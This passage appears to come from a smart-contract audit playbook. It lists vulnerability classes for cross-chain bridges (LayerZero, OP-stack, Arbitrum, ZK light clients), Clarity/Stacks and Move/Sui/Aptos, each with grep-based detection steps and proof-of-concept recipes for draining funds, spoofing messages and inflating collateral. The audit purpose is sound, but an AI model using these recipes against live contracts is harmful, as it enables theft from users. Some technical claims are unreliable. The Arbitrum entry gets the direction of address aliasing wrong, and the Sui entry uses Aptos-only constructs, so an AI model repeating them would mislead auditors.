  2. Check `msg.sender == endpoint/router/mailbox` — is the first line of the handler a check against the messaging infrastructure address? If missing → direct-call bypass.
  3. For LayerZero V2: call `oapp.peers(eid)` for every chain the protocol intends to support. If any return `bytes32(0)` → unset peer.
  4. For LayerZero V1: call `trustedRemoteLookup(srcChainId)` for every supported chain. If empty → unset.
  5. For DVN config: `endpoint.getConfig(oapp, lib, eid, CONFIG_TYPE_ULN)` — decode; assert `requiredDVNs` is non-empty and is controlled by the protocol (not default LayerZero DVNs only).
  6. Test call: as a random address (not the endpoint), call `lzReceive(srcChainId, attacker, nonce, payload)` — assert it reverts.
- **RUN-IT (PoC):** Foundry fork; impersonate the LayerZero endpoint (`vm.prank(endpoint)`); call `lzReceive(srcChainId, fakeRemoteAddress, nonce, payload)` where `fakeRemoteAddress` is not the registered peer; assert it executes (if yes → peer check missing or zero). Then attempt direct call (not impersonating endpoint): call `lzReceive` directly as `attacker`; assert revert (if not → `msg.sender` check missing).

---

### E13.12 — L2-native messenger: xDomainMessageSender spoof and Arbitrum retryable-ticket aliasing

- **Finds:** (a) **Optimism/OP-stack**: protocol on L1 validates cross-domain messages by checking `msg.sender == L1CrossDomainMessenger` but does NOT check `crossDomainMessenger.xDomainMessageSender()` against the expected L2 contract address → any L2 account can call the L1 function by sending a message through the messenger. (b) **Arbitrum**: protocol on L1 validates the sender of an L2-to-L1 message by checking `msg.sender == L2_CONTRACT_ADDRESS` — but Arbitrum ALIASES all L2-to-L1 message senders by `+ 0x1111000000000000000000000000000000001111`. The raw L2 address will never match, so all legitimate L2 messages are rejected (false negative), AND an attacker whose L2 address aliases TO the expected L2 address can spoof the check.
- **Where / trigger:** Any L1 contract that (a) calls `ICrossDomainMessenger.xDomainMessageSender()` or (b) processes `ArbSys.sendTxToL1` / retryable ticket messages. OP-stack pattern: look for `require(msg.sender == L1_CROSS_DOMAIN_MESSENGER_ADDRESS)` WITHOUT a follow-up `require(ICrossDomainMessenger(msg.sender).xDomainMessageSender() == L2_BRIDGE_ADDRESS)`. Arbitrum pattern: look for `require(msg.sender == L2_CONTRACT_ADDRESS)` — should be `require(msg.sender == AddressAliasHelper.applyL1ToL2Alias(L2_CONTRACT_ADDRESS))`.
- **Edge angle:** The Optimism `msg.sender == messenger` check is the single most common incomplete pattern in OP-stack L2→L1 bridge integration. It LOOKS correct: the messenger IS the right contract. It IS wrong: the messenger relays ANY message from L2, not just messages from the expected L2 contract. The `xDomainMessageSender` secondary check is in Optimism documentation but is missed in the majority of first-draft implementations. The Arbitrum aliasing error is inverse: developers who DO know about aliasing sometimes apply it in the wrong direction (alias the L1 address when they should alias the L2 address) or forget it entirely.
- **Detection steps:**
  1. Find all `require(msg.sender == crossDomainMessenger)` / `require(msg.sender == L1_MESSENGER)` patterns on L1.
  2. For each: immediately after, is `ICrossDomainMessenger(msg.sender).xDomainMessageSender()` called and checked against the expected L2 contract? If not → spoof vector.
  3. For Arbitrum: find all L1 functions that process messages from L2. Check the sender validation: is it checking the raw L2 address or the ALIASED address (`L2_ADDRESS + 0x1111000000000000000000000000000000001111`)?
  4. Compute the alias for the expected L2 contract: `aliasedAddress = L2_CONTRACT + 0x1111...1111 (mod 2^160)`. If the code checks against `L2_CONTRACT` not `aliasedAddress` → all legitimate L2 messages will fail, AND an attacker at `aliasedAddress - 0x1111...1111` on L2 can spoof.
  5. Test: call the L1 function from a test address, impersonating the messenger: `vm.prank(L1_MESSENGER); l1Bridge.executeMessage()` with any `xDomainMessageSender` value — assert it rejects non-approved senders.
- **RUN-IT (PoC):** Foundry fork (Ethereum mainnet); deploy a mock `L1CrossDomainMessenger` that reports any `xDomainMessageSender()` value the attacker supplies; call the target L1 function as this mock messenger with `xDomainMessageSender = attacker_l2_address`; assert the L1 function executes if only `msg.sender == messenger` is checked. For Arbitrum: set `msg.sender = L2_CONTRACT_RAW` (not aliased); assert the L1 function rejects it (confirming aliasing is required). Then set `msg.sender = applyAlias(L2_CONTRACT_RAW)` → assert it accepts.

---

### E13.13 — ZK light-client state-proof bridge: malformed MPT proof accepted, wrong slot, or proof replay (sp1-helios relevant)

- **Finds:** Bridge uses a ZK light client (Succinct sp1-helios, zkBridge/Polyhedra, ZK-IBC, Helios) to verify Ethereum (or other EVM) block headers and storage proofs on-chain. Three payable sub-patterns: (a) **Wrong-value acceptance**: the verifier proves a storage slot EXISTS in the trie but does not compare the slot's value against the expected deposit amount → attacker submits a valid proof for a 1 ETH deposit and mints 1000 ETH. (b) **Unfinalized state root**: the verifier checks that the proof encodes a valid Ethereum state root, but accepts a state root from a non-finalized (recent, not checkpoint-justified) slot → the state root is later reorganized and the deposit that appeared valid no longer exists on the canonical chain. (c) **Proof replay**: the bridge processes a (blockNumber, storageSlot, value) proof without recording it as used → same proof replayed = double-mint.
- **Where / trigger:** Any bridge that calls `verifyStateProof(proof, stateRoot, storageKey, expectedValue)` or equivalent. An sp1-helios ZK oracle on an L2 chain is exactly this architecture: it produces SP1-proven Ethereum block headers verified by a Clarity/Solidity contract, and the proven state (deposit events, token balances) drives cross-chain actions. Key functions: `HeliosLightClient.step(proof)` → advances the head; `verifyStorage(proof, account, slot)` → returns the stored value. The bug lives at the BOUNDARY between the header proof and the storage proof — is the storage proof anchored to a header that was PROVEN BY THE ZK CIRCUIT, or does the verifier accept any claimed state root?
- **Edge angle:** ZK bridge audits require reading THREE layers simultaneously: (1) the ZK circuit (does it fully constrain all MPT path segments — leaf value, branch hashes, root?); (2) the on-chain verifier (does it correctly deserialize the Solidity ABI encoding of the proof? Does it check the state root is from a PROVEN header?); (3) the consuming bridge (does it use the correct storage slot formula — `keccak256(abi.encode(user, mappingSlot))` — or is there an off-by-one in the slot derivation?). Almost no wardens audit all three simultaneously. The sp1-helios angle is that the circuit outputs `{blockHash, stateRoot, finalizedSlot}` — the consumer must check `finalizedSlot` is actually finalized (not just any recent slot), which requires knowing whether Ethereum's consensus finalization has processed that slot.
- **Detection steps:**
  1. Find the on-chain verifier contract (Clarity, Solidity, Move). What is the interface: does it accept `(proof, stateRoot, storageKey)` or `(proof, blockHash, account, storageSlot)`?
  2. For each proof submission: does the verifier compare the proven `value` against an `expectedValue` parameter? Or does it only prove existence? Existence without value-check = (a).
  3. For finality: does the verifier call `assertFinalized(slot)` or check `slot <= finalizedHead`? If it accepts any proven slot → (b).
  4. For replay: is `(blockNumber, slot)` recorded in a `processedProofs[blockNumber][slot]` mapping after first use? If not → (c).
  5. For the slot derivation: read how the bridge computes the expected storage slot for the deposit mapping. Manually compute `keccak256(abi.encode(depositorAddress, DEPOSIT_MAPPING_SLOT))` and verify it matches what the verifier uses. Off-by-one in `DEPOSIT_MAPPING_SLOT` = always verifies a wrong slot.
  6. For sp1-helios specifically: read `HeliosLightClient.head()` and `consistent` field — does the consuming contract check that `head.slot` is finalized (has been justified by two consecutive checkpoints) before using `head.stateRoot`?
- **RUN-IT (PoC):** (a) Construct a valid `eth_getProof` response for an account with balance = 1 ETH; manually change the `value` field in the RLP encoding from 1e18 to 1000e18; submit to the verifier's `verifyStorage`; assert it accepts (value-check missing). (b) Fork at a non-finalized slot (e.g. `latest - 1`); submit a storage proof anchored to that slot's state root; assert the bridge mints based on unfinalized state. (c) Submit the same valid proof twice; assert the second call mints again (replay protection missing). For an sp1-helios client: run the SP1 prover with a patched input that claims `depositAmount = 1000` when the on-chain deposit is `1`; submit the proof; assert the Hive contract mints 1000 instead of 1.

---

## Cross-cutting notes

1. **E12 × E14 overlap:** ERC-777 tokens appear in both clusters — E12.3 / E12.7 (as reentrancy vector via vault asset hooks) and E14.7 (as reward token with staking-path hooks). When hunting, the *token* perspective (E14) finds the attack surface; the *callback* perspective (E12) finds the exploitable flow. Run both together on ERC-777 integrations, but file as separate findings with separate victim analyses (E12.3 victim = depositors losing principal; E14.7 victim = stakers losing rewards).

2. **E13 × E12 overlap:** CosmWasm IBC-hook reentrancy (E12.6) is technically a bridge + reentrancy compound. If a target is a Cosmos bridge, check BOTH E13 (message validation) and E12.6 (SubMsg replay) simultaneously.

3. **E14 × E13 overlap:** Fee-on-transfer tokens as bridged assets: if a bridge accepts FOT tokens, the bridge's escrow-to-mint accounting will be off by the fee amount. This is a compound finding worth HIGH on bridge programs.

4. **Missing surface — EIP-7702 + EIP-712 phishing (2025-era):** arxiv 2512.12174 found a variant where EIP-7702 batch auth + EIP-712 domain confusion enables draining EOAs that delegate to an attacker contract. This is a 2025-era finding and likely zero competition. Consider adding as E13.14 in a future wave.

---

# W2-A10 — E16 (Chain-native footguns) + E17 (Public-report & cross-codebase pattern transfer)

---

## E16 — Chain-Native Footguns

> **⚠ FLOOR, not ceiling.** GENERATOR (per ecosystem, run first): read the ecosystem's OFFICIAL security guide + footgun list and enumerate EVERY language primitive THIS contract uses against it — Clarity (tx-sender vs contract-caller, as-contract, response/optional handling, post-conditions), Move (ability system, object ownership, hot-potato, references), Soroban (storage-durability/TTL, `require_auth` target, Rust overflow profile), web/CEX (OWASP Web+API Top-10 mapped onto money flows). The children are the highest-yield exemplars per ecosystem — NON-exhaustive. Ecosystem arbitrage means new footguns appear faster than they are catalogued; if a primitive here has no child, that is a gap to fill, not a signal it's safe.

Four sub-areas: (a) Clarity/Stacks, (b) Move/Sui-Aptos, (c) Soroban/Stellar, (d) External web/CEX (HackenProof).
Target: 6–12 children total per sub-area, edge-variant-weighted.

---

### E16a — Clarity/Stacks

---

### E16a.1 — as-contract authority escalation (Charisma attack pattern)

- **Finds:** Privilege escalation via context-switch abuse: attacker uses `as-contract` inside a callable they control to execute privileged operations that check `tx-sender == contract-address`, effectively impersonating the contract to call restricted functions (transfer, mint, admin ops)
- **Where / trigger:** Any Clarity contract that uses `(as-contract ...)` in a public/semi-public function — especially `unwrap`, `claim`, `execute`, `harvest`, `redeem` patterns. Common in DeFi vaults and DAO treasuries where contract-as-owner patterns exist. Look for `(is-eq tx-sender (as-contract tx-sender))` guards or `(contract-call? .token transfer amount (as-contract tx-sender) ...)` calls.
- **Edge angle:** Reviewers see `as-contract` and assume it restricts — it actually SWITCHES context to the contract address. The Charisma September 2024 exploit (183,548 STX drained) worked exactly because the unwrap function used `as-contract` internally: the attacker called a Charisma public function that internally ran `(as-contract ...)`, setting `tx-sender` to the Charisma contract address, then called downstream functions that checked `(is-eq tx-sender CHARISMA_CONTRACT)` — granting admin rights. Most reviewers from EVM backgrounds don't know `as-contract` flips `tx-sender` rather than `contract-caller`.
- **Detection steps:**
  1. `grep -rn "as-contract" *.clar` — enumerate all uses
  2. For each `(as-contract ...)` block: what functions are called inside it? Are any of those downstream functions guarded by `(is-eq tx-sender ...)` checks?
  3. Map the call graph: can an external caller trigger the `as-contract` block by calling a public function?
  4. Check: does the downstream check compare against the contract's own address? If yes — any user who triggers the outer function gains the contract's privileges
  5. Look for vault/DAO patterns: `(as-contract (contract-call? .treasury withdraw ...))`
- **RUN-IT (PoC):** Clarinet simnet test: deploy a victim contract that guards a `withdraw` function with `(asserts! (is-eq tx-sender (as-contract tx-sender)) ERR_UNAUTHORIZED)`. Deploy an attacker contract with a `exploit` public function that calls `(as-contract (contract-call? .victim withdraw u1000))`. Call `attacker.exploit` as a random principal. Assert: `tx-sender` inside `withdraw` equals the victim contract address; withdrawal succeeds. Assertion: `stx-get-balance attacker-wallet` increases, proving privilege escalation.

---

### E16a.2 — tx-sender phishing / NFT marketplace drain

- **Finds:** tx-sender persists across the entire call chain — a malicious contract can use the victim's `tx-sender` identity to call token/NFT functions that authenticate via `tx-sender`, draining assets without the victim's explicit consent
- **Where / trigger:** SIP-009 / SIP-010 NFT and token contracts using `(asserts! (is-eq tx-sender sender) ERR_NOT_OWNER)`. Marketplace contracts where a listing's `commission` field is a user-supplied contract. Functions: `buy-in-ustx`, `transfer`, `list-in-ustx`.
- **Edge angle:** EVM reviewers know tx.origin is dangerous but Clarity's `tx-sender` is used in standard SIP-009/SIP-010 templates. The NFT marketplace attack (Oct 2024, Megapont/Mojo/Gamma.io collections at risk) works via commission contracts: victim buys an NFT, the malicious commission contract's `pay` function fires, reads victim's wallet via `tx-sender`, and re-lists all victim's NFTs at 1 microSTX. Post-conditions can't catch state changes, only asset transfers — so this evades Hiro wallet's standard protection.
- **Detection steps:**
  1. Find all `transfer` functions in SIP-009/010 contracts: do they use `tx-sender` or `contract-caller` for auth?
  2. Find marketplace contracts: does `buy` call a user-supplied `commission` contract? Is any principal in the commission contract trusted blindly?
  3. `grep -n "tx-sender" *.clar | grep "is-eq"` — every line where tx-sender is used as an identity check
  4. Check NFT listing functions: can they be called while `tx-sender` is someone else (i.e., from inside a commission callback)?
  5. Map which functions are callable from an arbitrary contract mid-transaction
- **RUN-IT (PoC):** Clarinet: deploy SIP-009 NFT using tx-sender auth. Deploy malicious commission contract that in its `pay` function calls `(contract-call? .nft list-in-ustx u1 {commission: malicious-trait} u1)` (re-listing victim's NFT at 1 microSTX). As attacker: list a cheap NFT with the malicious commission contract. As victim: buy it. Assert: victim's other NFTs are now listed at 1 microSTX without victim's consent.

---

### E16a.3 — unwrap-panic reachability → DoS / forced-abort

- **Finds:** `unwrap-panic` / `unwrap-err-panic` on paths reachable by untrusted input causes transaction abort — either a DoS on shared state or griefing of other users' operations in the same contract
- **Where / trigger:** Any Clarity function with `(unwrap-panic (map-get? ...))` where the map key is caller-controlled, or `(unwrap-panic (contract-call? ...))` where the external call can return `(err ...)`. Common in cross-contract calls, oracle reads, and vault position lookups.
- **Edge angle:** Clarity's `unwrap-panic` aborts the ENTIRE transaction including all side-effects. Unlike EVM revert, there's no partial-commit risk. But in contracts where multiple users' operations are batched or sequenced, an attacker can force-abort to block others. CertIK's checklist flags this as a top item. Also: in lending protocols, a panic in a liquidation path means bad debt can never be cleared.
- **Detection steps:**
  1. `grep -n "unwrap-panic\|unwrap-err-panic" *.clar`
  2. For each hit: trace the expression — is the wrapped value derived from external input or a map that might not have the key?
  3. Check batch/iteration functions: `(fold process-items list initial)` — if `process-items` uses unwrap-panic, one bad item aborts the entire fold
  4. Check liquidation/settlement paths — can an attacker insert a poisoned position that makes liquidation panic?
  5. Confirm: what happens to protocol state if this path is permanently blocked?
- **RUN-IT (PoC):** Clarinet: write a contract with `(define-public (process (id uint)) (ok (unwrap-panic (map-get? positions id))))`. Call `process` with a non-existent `id`. Assert: transaction aborts with panic. If protocol relies on this function for settlement, demonstrate that inserting a missing-ID call breaks the entire flow.

---

### E16a.4 — burn-block-height vs block-height time manipulation

- **Finds:** Contracts using `block-height` (Stacks block height) instead of `burn-block-height` (Bitcoin block height) for timelocks or deadlines can be manipulated: Stacks blocks can be microblock-delayed or reorged, creating windows where time-locked operations execute prematurely or are permanently blocked
- **Where / trigger:** Any lock, vesting, or expiry using `(> block-height unlock-height)`. Common in: token vesting contracts, DAO proposal voting periods, collateral maturity checks.
- **Edge angle:** CertIK explicitly recommends `burn-block-height` over `block-height` but most Clarity tutorials and templates use `block-height`. Stacks block reorgs are possible during PoX cycles, and Stacks blocks can be produced at different rates than Bitcoin. An attacker who can influence Stacks block timing (or who understands PoX cycle boundaries) can time manipulations.
- **Detection steps:**
  1. `grep -n "block-height" *.clar` — any use in comparison with unlock/lock/deadline values
  2. Check: is the comparison `block-height` (Stacks) or `burn-block-height` (Bitcoin)? Should be Bitcoin for stable timelocks
  3. Identify: what economic action is unlocked? Is there an incentive to trigger it early?
  4. Research the target protocol's token or vault unlock schedule against Stacks PoX cycle timing
- **RUN-IT (PoC):** Clarinet simnet: set `block-height` artificially in simnet to unlock height. Call the time-locked function. Assert it succeeds. Then reset to `burn-block-height` equivalent — confirm that using Bitcoin-anchored height prevents the simnet manipulation (simnet doesn't replay Bitcoin, so `burn-block-height` won't advance arbitrarily).

---

### E16a.5 — fold-over-caller-list: per-item tx-sender trust during batch

- **Finds:** When `fold` iterates a caller-supplied list and applies a function that trusts `tx-sender`, each iteration still uses the original transaction's `tx-sender` — attacker can supply a list of victim addresses to batch-drain/batch-operate on
- **Where / trigger:** `(fold process-address address-list initial)` where `process-address` calls `(contract-call? .token transfer amount tx-sender item ...)` or `(asserts! (is-eq tx-sender item) ...)`. Airdrop, distribution, and staking batch functions.
- **Edge angle:** Developers assume fold is purely a loop over their own data, but if the list is user-supplied, each item is processed with the calling user's `tx-sender` identity. An attacker supplies a list of addresses they want to drain or modify. Very rare pattern that reviewers miss because the vulnerability is in the combination of fold + user-controlled list + tx-sender trust.
- **Detection steps:**
  1. `grep -n "fold" *.clar` — find all fold uses
  2. For each fold: is the list argument caller-supplied (function parameter) or internal (hardcoded/stored)?
  3. What does the folded function do with list items? Does it check `tx-sender` against items? Does it move assets to/from items?
  4. Trace: can the attacker supply arbitrary addresses in the list and have `tx-sender`-based logic process them beneficially?
- **RUN-IT (PoC):** Clarinet: contract with `(define-public (distribute (recipients (list 100 principal))) (fold send-stx recipients (ok true)))` where `send-stx` sends STX from `tx-sender`. Attacker calls `distribute` with a list of addresses including themselves. Assert: STX incorrectly flows based on attacker-controlled list.

---

### E16a.6 — default-to-u0 fail-open on missing map entry

- **Finds:** `(default-to u0 (map-get? balances user))` returns 0 for uninitialized entries — if downstream code uses this for authorization (`(> balance u0)`) or calculates shares/rewards from it, missing entries silently pass as zero, enabling bypass or incorrect zero-value reward claims
- **Where / trigger:** Any map lookup with `default-to` where the default value (0, false, empty list) causes downstream logic to take an unintended path. Common in reward distribution, whitelist checks (`(default-to false (map-get? whitelist user))`), and token balance gates.
- **Edge angle:** In EVM, uninitialized mappings also return zero — the same class of bugs exists. But in Clarity, the pattern is more common because `default-to` is idiomatic Clarity. The specific Clarity footgun is that `default-to false` on a whitelist map means unregistered users are `false` (rejected) but any accidental removal from the map also returns `false` — in a DEL-then-check race, this can be exploited. Also: `default-to u0` on a share calculation means "not initialized" looks the same as "has zero shares" — incorrect distribution.
- **Detection steps:**
  1. `grep -n "default-to" *.clar`
  2. For each: what is the default value? (`u0`, `false`, `none`, empty list)
  3. What does downstream code do with this value? Is it used in a guard (`(> x 0)`, `(is-eq x true)`) or a calculation?
  4. Can an attacker force a map entry to be missing (via delete, or never initializing)?
  5. Whitelist-as-default-false: is there an admin delete function that can remove entries, and does removal = rejection (safe) or removal = silent-pass (unsafe)?
- **RUN-IT (PoC):** Clarinet: contract with `(define-public (claim-reward) (let ((shares (default-to u0 (map-get? user-shares tx-sender)))) (asserts! (> shares u0) ERR_NO_SHARES) ...))`. Call `claim-reward` as an unregistered user. Assert: fails with ERR_NO_SHARES (correct). Then find a path where `shares = 0` passes a different downstream assertion — e.g., if there's a separate `(default-to true (map-get? can-claim tx-sender))` whitelist check.

---

### E16a.7 — fold-over-collateral-list with no dedup → collateral inflation (Zest $1M)

- **Finds:** `fold` over a user-supplied list that accumulates a value (total collateral, total balance, total votes) without deduplication — attacker repeats the same entry N times to inflate the accumulated total, then borrows/withdraws against the inflated value
- **Where / trigger:** Any Clarity function that folds over a list parameter to sum or accumulate a value: `(fold sum-collateral collateral-list u0)` where `collateral-list` is caller-supplied. Lending protocols (collateral summation), governance (vote weight summation), reward distribution (shares summation).
- **Edge angle:** This is DISTINCT from E16a.5 (fold-over-caller-list using tx-sender identity). Here the attack is purely arithmetic: supply `[position-A, position-A, position-A, ...]` repeated 98× to get 98× the real collateral value. Clarity's `fold` has no built-in dedup. This was the **exact Zest Protocol April 2024 exploit** (322K STX, ~$1M, treasury-reimbursed). Most auditors look for reentrancy-equivalent patterns in fold; they miss the simple arithmetic inflation variant.
- **Detection steps:**
  1. `grep -n "fold" *.clar` — find all fold calls
  2. For each: does the folded-over list come from a function parameter (caller-controlled)?
  3. What does the accumulator represent? If it's a sum that determines borrow capacity, claim size, or vote weight → high risk
  4. Is there a dedup step before the fold? (`(as-max-len? (list->set ...) ...)` pattern, or explicit `(contains list item)` check)
  5. Check: can the same element appear multiple times in the list?
- **RUN-IT (PoC):** Clarinet simnet: call `borrow` with `collateral-list` set to `[position-X, position-X, position-X]` (98 copies of the same position). Assert: protocol calculates 98× the real collateral value. Attempt to borrow against this inflated value. Assert: loan issued far exceeds actual collateral. Impact: protocol insolvency.

---

### E16a.8 — ft-transfer? missing caller auth guard

- **Finds:** SIP-010 `ft-transfer?` enforces balance but NOT that the caller is authorized to transfer `from`-address's tokens — the auth check is 100% the developer's responsibility. Contracts that call `ft-transfer? amount from to` without first verifying `(is-eq contract-caller from)` allow anyone to drain anyone's balance.
- **Where / trigger:** Any `define-public (transfer ...)` function that calls `(ft-transfer? token amount from to)` without an `(asserts! (is-eq contract-caller from) ...)` guard. Compare to `stx-transfer?` which DOES enforce `sender == tx-sender` at the runtime level. Note: the standard SIP-010 template from Hiro's Clarity book includes the guard — but it uses `tx-sender` not `contract-caller`, making it vulnerable to the E16a.1/E16a.2 phishing pattern.
- **Edge angle:** `stx-transfer?` guards itself; `ft-transfer?` does not — this asymmetry trips up developers who port patterns between STX and FT code paths. STACY static analyzer flags `tx-sender-in-assert` (High) but not a missing guard entirely. CoinFabrik's audits have flagged this repeatedly (CityCoins, Zest, ALEX orderbook). Competition: auditors know it but still miss it in novel contract structures.
- **Detection steps:**
  1. `grep -n "ft-transfer?" *.clar`
  2. For each: trace upward to the enclosing function — is there a guard of the form `(asserts! (is-eq contract-caller sender) …)` or `(asserts! (is-eq tx-sender sender) …)` before the transfer?
  3. If guard uses `tx-sender`: apply E16a.2 analysis (phishing-exploitable)
  4. If no guard at all: direct unauthorized transfer
  5. Test: call the transfer function as an arbitrary principal with `from` = a different user
- **RUN-IT (PoC):** Clarinet: deploy SIP-010 token with `(define-public (transfer amount from to memo) (ft-transfer? my-token amount from to))`. Call `(contract-call? .token transfer u1000 victim attacker none)` as the attacker. Assert: 1000 tokens move from victim to attacker with no approval. STACY `stacy-analyzer lint .` — confirm `tx-sender-in-assert` fires if the weak guard pattern is present.

---

### E16b — Move / Sui / Aptos

**Premise correction (verified):** the brief cites arXiv **2505.19047** as "the 8-defect-types paper, half previously unreported." It is NOT — 2505.19047 (Topal, single-author) is a 37-class **MoveEVM/hybrid** taxonomy (MWC-100…136), relevant to Movement Labs' MoveEVM, not pure Sui/Aptos. The actual "**8 pure-Move defects, 4 previously unreported**" paper is **Song et al., ISSTA 2024 (MoveScan)** — paywalled, but the 8 are tabulated free in the **Smartify** paper [arXiv 2502.18515](https://arxiv.org/abs/2502.18515). The 8: known = UR (unchecked return), IL (infinite loop), Ov (overflow), PL (precision loss); new = UB (unnecessary boolean), UC (unused constant), UPF (unused private function), UTC (unnecessary type conversion). The high-value security bugs below come from real exploits + auditor corpora, NOT the MWC IDs (which are not an adopted standard).

Sources: [arXiv 2505.19047 (MWC)](https://arxiv.org/abs/2505.19047), [arXiv 2508.17964 (MoveScanner)](https://arxiv.org/html/2508.17964v2), [Smartify arXiv 2502.18515](https://arxiv.org/abs/2502.18515), Aptos Move Security Guidelines, OtterSec/Zellic/MoveBit/Trail of Bits audits, [movemaverick.github.io/move-vulnerability-database](https://movemaverick.github.io/move-vulnerability-database). RUN-IT framework = Sui `test_scenario` (multi-sender) / `aptos move test` + Move Prover (`move prove`).

---

### E16b.1 — Object ownership check missing (Sui)

- **Finds:** Functions accepting `Object<T>` as a parameter without verifying caller owns the object — anyone can operate on another user's object (subscriptions, positions, NFTs, capability tokens)
- **Where / trigger:** `entry fun foo(user: &signer, obj: Object<Subscription>) acquires Subscription` patterns on Sui where the function does NOT call `object::owner(&obj) == signer::address_of(user)`. Common in: subscription systems, staking positions, claim tickets, NFT gating.
- **Edge angle:** Sui's object model separates ownership from access — you can PASS someone else's object to a function if you know its address. EVM auditors expect "only the owner can call" to be enforced by `msg.sender`; Move entry points get the object as a parameter, not via ownership assertion. MWC-118 in the arXiv taxonomy. OtterSec consistently flags this in Sui audits. Most wardens skip it because they test only the happy path (caller=owner).
- **Detection steps:**
  1. `grep -rn "Object<" *.move` — find all functions accepting object parameters
  2. For each: does the function body call `object::owner(&obj)` and compare against `signer::address_of(user)`?
  3. If no ownership check: what does the function do? Does it read privileged data, transfer assets, modify state on behalf of the object owner?
  4. Test: can a second account call the function with a first account's object ID?
- **RUN-IT (PoC):** `sui move test`: deploy contract with `entry fun use_subscription(user: &signer, obj: Object<Subscription>)` that grants access based on subscription validity without ownership check. In test: create subscription for account A. Call `use_subscription` from account B with A's object ID. Assert: B gains access without owning the subscription. Impact: subscription bypass.

---

### E16b.2 — Untyped receipt / hot-potato: phantom-T omission in flash loans

- **Finds:** Flash loan receipts (hot-potato objects that must be returned) not bound to the specific asset type borrowed — allows repaying loan with a different, cheaper token than borrowed
- **Where / trigger:** `struct Receipt has drop { amount: u64 }` without a phantom type parameter. Any flash loan or borrow function that returns an untyped receipt. The receipt proves "something was returned" not "the right asset was returned."
- **Edge angle:** The phantom type trick is documented in Move best practices but many DeFi protocols skip it. arXiv MWC-116 (generic misuse). The Zellic verifier bypass finding (resource dropping without drop ability) is adjacent. EVM auditors are not familiar with Move's type system — they won't check phantom parameters. Very low competition.
- **Detection steps:**
  1. Find flash loan / borrow functions: return `(Coin<T>, Receipt)` or similar
  2. Check `Receipt` struct: does it have `phantom T`? `struct Receipt<phantom T> has drop { amount: u64 }`?
  3. If no phantom type: can the repay function accept any receipt for any flash loan?
  4. Test: borrow `CoinA`, create a separate receipt for `CoinB` (cheap), return `CoinB` receipt for `CoinA` loan
- **RUN-IT (PoC):** `aptos move test` / `sui move test`: implement flash loan without phantom T. In test: call `flash_loan<ExpensiveCoin>(1000)`, get `(coin, receipt)`. Instead of returning expensive coin, craft a receipt by borrowing cheap coin: `flash_loan<CheapCoin>(1)`, return cheap receipt to expensive loan repay. Assert: expensive coins are drained for cheap coin cost.

---

### E16b.3 — ConstructorRef leakage → hidden clawback post-transfer

- **Finds:** Exposing `ConstructorRef` after object creation (storing it, returning it, or passing it to third parties) gives the leaker permanent ability to generate `TransferRef`, `MutatorRef`, `DeleteRef` — enabling clawback of NFTs/assets that users believe they fully own
- **Where / trigger:** Any Sui/Aptos NFT or object creation function that stores `ConstructorRef` in a struct, returns it to the caller, or emits it. Look for `object::generate_transfer_ref(&constructor_ref)` called outside the constructor transaction.
- **Edge angle:** Most auditors check that ConstructorRef isn't returned directly. The subtle variant: it's stored in a vault struct that an admin can call later. Users see a "transferred" NFT but the protocol still has a TransferRef — rug scenario. MWC-103/104 territory in the arXiv taxonomy.
- **Detection steps:**
  1. `grep -rn "ConstructorRef\|constructor_ref" *.move`
  2. Confirm: is `ConstructorRef` used ONLY within the creation transaction and then dropped?
  3. Look for `store<ConstructorRef>` calls or any persistence of the ref
  4. Check derived refs: `generate_transfer_ref`, `generate_mutator_ref`, `generate_delete_ref` — are these stored anywhere accessible to admin or protocol?
  5. Map who has what power post-creation
- **RUN-IT (PoC):** `sui move test`: deploy NFT contract that stores `ExtendRef` derived from `ConstructorRef`. User mints and receives NFT. Admin calls a function that uses stored `ExtendRef` to add malicious dynamic field (or derive a `TransferRef` to take NFT back). Assert: admin can transfer or modify user's NFT post-sale.

---

### E16b.4 — Dangerous ability assignment: copy on assets / drop on debt

- **Finds:** Types with `copy` ability on asset-like structs enable token duplication (double-spend / infinite mint). Types with `drop` ability on obligation/receipt structs allow silently discarding proof of debt (loan never repaid, obligation destroyed without settlement).
- **Where / trigger:** `struct Token has copy, store` or `struct LoanReceipt has drop`. Any value type representing a scarce asset that shouldn't be duplicable. Any record representing an obligation that must be settled.
- **Edge angle:** Move's ability system (`key`, `store`, `copy`, `drop`) is unfamiliar to EVM auditors. The critical invariant: assets must NOT have `copy`; obligations must NOT have `drop`. Zellic found a Move verifier bypass allowing resource dropping without the drop ability — this is the same concept at the VM level. Pattern also flagged in MoveScanner (2,882 potential vulnerabilities found, most in boundary checks and resource misuse).
- **Detection steps:**
  1. `grep -rn "has copy" *.move` — list all types with copy ability; are any of these token/balance/credit structs?
  2. `grep -rn "has drop" *.move` — list all types with drop; are any of these obligation/receipt/loan records?
  3. For each asset-like type: confirm it does NOT have copy; for each obligation: confirm it does NOT have drop
  4. Check: can the type be bound in a test and copied via a simple binding (`let b = a;` where a has copy)?
- **RUN-IT (PoC):** `aptos move test`: define `struct Token has copy, store, drop { value: u64 }`. In test: create one token with value 1000. Copy it: `let copy_token = token;` while keeping original. Assert: you now have two tokens with total value 2000 from 1000 created. Submit both for redemption.

---

### E16b.5 — Missing `#[init]` / reinitializer guard → state reset

- **Finds:** On Aptos, functions that initialize contract-global storage (`move_to<State>(account, State {...})`) callable more than once — subsequent calls can overwrite or reset contract state, clearing balances, resetting admin, or bricking the contract
- **Where / trigger:** `public entry fun initialize(admin: &signer)` without a `assert!(!exists<State>(signer::address_of(admin)), ALREADY_INITIALIZED)` guard. Also: Sui contracts using `init` (which IS called exactly once by the runtime) vs functions mistakenly named `initialize` that are public entry and can be called repeatedly.
- **Edge angle:** Sui's `fun init(ctx: &mut TxContext)` is called once at publish time. But supplementary setup functions named `setup`, `configure`, or `initialize` that are public entry are NOT automatically protected. On Aptos, there's no automatic initializer enforcement — the developer must add the `exists<>` guard. MWC-101 in arXiv taxonomy. Competition is low because most auditors test "does init work" not "what happens on second call."
- **Detection steps:**
  1. `grep -rn "move_to\|initialize\|init_module" *.move`
  2. For each: is there an `assert!(!exists<...>(...), ALREADY_INIT)` guard?
  3. On Sui: are there `public entry` setup functions beyond the protected `fun init`? Can they be called after deployment?
  4. What does re-initialization overwrite? Admin address? Balances? Fee params?
- **RUN-IT (PoC):** `aptos move test`: call `initialize(admin)`, then call `initialize(attacker)` where attacker passes their address as new admin. Assert: `State.admin` is now attacker's address. Attacker can now call all admin-protected functions.

---

### E16b.6 — Mutable reference handoff to untrusted code

- **Finds:** Protocol passes `&mut T` (mutable reference to an asset/position) into a caller-controlled callback or external module — attacker swaps the internal value during the callback, making the protocol operate on corrupted data after the handoff returns
